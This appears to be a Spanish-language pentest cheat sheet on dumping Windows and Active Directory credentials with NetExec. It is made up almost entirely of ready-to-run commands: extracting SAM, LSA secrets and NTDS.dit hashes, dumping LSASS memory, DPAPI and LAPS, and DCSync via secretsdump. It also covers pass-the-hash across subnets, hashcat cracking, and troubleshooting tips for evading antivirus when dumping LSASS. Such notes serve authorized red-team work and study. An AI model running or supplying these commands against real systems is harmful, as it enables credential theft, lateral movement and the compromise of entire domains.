---
tags:
  - windows
  - netexec
  - active-directory
  - credenciales
  - dump
  - post-explotacion
  - lsass
  - sam
  - NTDS
---
## Uso

Con acceso de administrador local, NetExec permite extraer credenciales almacenadas en múltiples ubicaciones del sistema: SAM (cuentas locales), LSA Secrets (credenciales de servicios y caché de dominio), LSASS (sesiones activas en memoria) y NTDS.dit (todos los hashes del dominio, solo en DCs). Estos secretos permiten movimiento lateral y escalada de privilegios.

Casos de uso principales:
- Extraer hashes locales del SAM para Pass-the-Hash
- Dumpar LSA secrets para credenciales de servicios
- Volcar LSASS para obtener credenciales en texto claro o hashes de sesiones activas
- Extraer todo el NTDS.dit para comprometer el dominio completo

---

## Cheat Sheet

```bash
# --- SAM (hashes de cuentas locales) ---
nxc smb <IP> -u <u> -p <p> --sam

# SAM en rango de hosts
nxc smb <IP>/24 -u Administrator -H <hash> --local-auth --sam

# --- LSA Secrets ---
nxc smb <IP> -u <u> -p <p> --lsa

# --- NTDS.dit (solo en Domain Controllers) ---
nxc smb <IP> -u <u> -p <p> --ntds
nxc smb <IP> -u <u> -p <p> --ntds --users <username>   # usuario específico
nxc smb <IP> -u <u> -p <p> --ntds drsuapi               # método DCSync via DRSUAPI
nxc smb <IP> -u <u> -p <p> --ntds vss                   # método Volume Shadow Copy

# --- LSASS (credenciales en memoria) ---
# Módulo lsassy (no toca disco directamente)
nxc smb <IP> -u <u> -p <p> -M lsassy

# Nanodump (evasivo)
nxc smb <IP> -u <u> -p <p> -M nanodump

# Procdump (menos evasivo)
nxc smb <IP> -u <u> -p <p> -M procdump

# Módulo handlekatz
nxc smb <IP> -u <u> -p <p> -M handlekatz

# --- DPAPI (credenciales de aplicaciones Windows) ---
nxc smb <IP> -u <u> -p <p> -M dpapi

# --- Secretos en descripciones LDAP ---
nxc ldap <IP> -u <u> -p <p> -M get-desc-users

# --- LAPS (contraseñas de admin local gestionadas) ---
nxc ldap <IP> -u <u> -p <p> -M laps

# --- Reutilizar credenciales obtenidas ---
# Pass-the-Hash
nxc smb <IP>/24 -u Administrator -H <NT_hash> --local-auth

# Verificar en qué hosts funciona el hash
nxc smb <IP>/24 -u Administrator -H <NT_hash> --local-auth | grep Pwn3d

# DCSync desde Kali (si se tienen permisos DS-Replication)
secretsdump.py '<dominio>/<user>:<pass>@<DC_IP>'
secretsdump.py -hashes :<NT_hash> '<dominio>/<user>@<DC_IP>'
```

Fuentes de credenciales y lo que se obtiene:
| Fuente | Credenciales | Requiere |
|---|---|---|
| SAM | Hashes NT locales | Admin local |
| LSA | Creds de servicios, caché dominio | Admin local |
| LSASS | Hashes y a veces cleartext de sesiones activas | Admin local |
| NTDS.dit | Todos los hashes del dominio | Admin en DC |
| DPAPI | Contraseñas de navegadores, WiFi, etc. | Admin o usuario |
| Descripciones AD | Passwords hardcodeadas | User de dominio |
| LAPS | Contraseña admin local | Permiso de lectura LAPS |

Cracking de hashes obtenidos:
```bash
# NT hash
hashcat -m 1000 nt_hashes.txt rockyou.txt

# Con reglas
hashcat -m 1000 nt_hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

---

## Troubleshooting

**`--sam` devuelve error de acceso**
- Se necesita admin local en el host (verificar `Pwn3d!`)
- El servicio RemoteRegistry puede necesitar estar activo: `nxc smb <IP> -u <u> -p <p> -x 'sc start RemoteRegistry'`

**lsassy falla por AV**
- Cambiar método de dump: `nxc smb <IP> -u <u> -p <p> -M lsassy -o METHOD=nanodump`
- Probar `nanodump` o `handlekatz` como alternativas más evasivas
- Ver métodos disponibles: `nxc smb -M lsassy --options`

**`--ntds` falla o se cuelga**
- Probar con método VSS: `--ntds vss`
- En DCs con NTDS grande, puede tardar; dejar correr
- Asegurarse de ser Domain Admin o tener privilegios de backup

**LSA secrets no muestra contraseñas en claro**
- Los secretos están cifrados con la clave del sistema local (SYSKEY)
- NetExec los descifra automáticamente; si no aparecen en claro es que no hay contraseñas cacheadas
- Los servicios con cuentas locales `NT AUTHORITY\*` no tendrán contraseñas útiles

**DPAPI no devuelve credenciales**
- El usuario debe tener DPAPI blobs guardados (Credential Manager, navegadores)
- Puede necesitar la contraseña del usuario para descifrar masterkey
- Alternativa: `nxc smb <IP> -u <u> -p <p> -M dpapi -o ARGUMENTS='--target browser'`
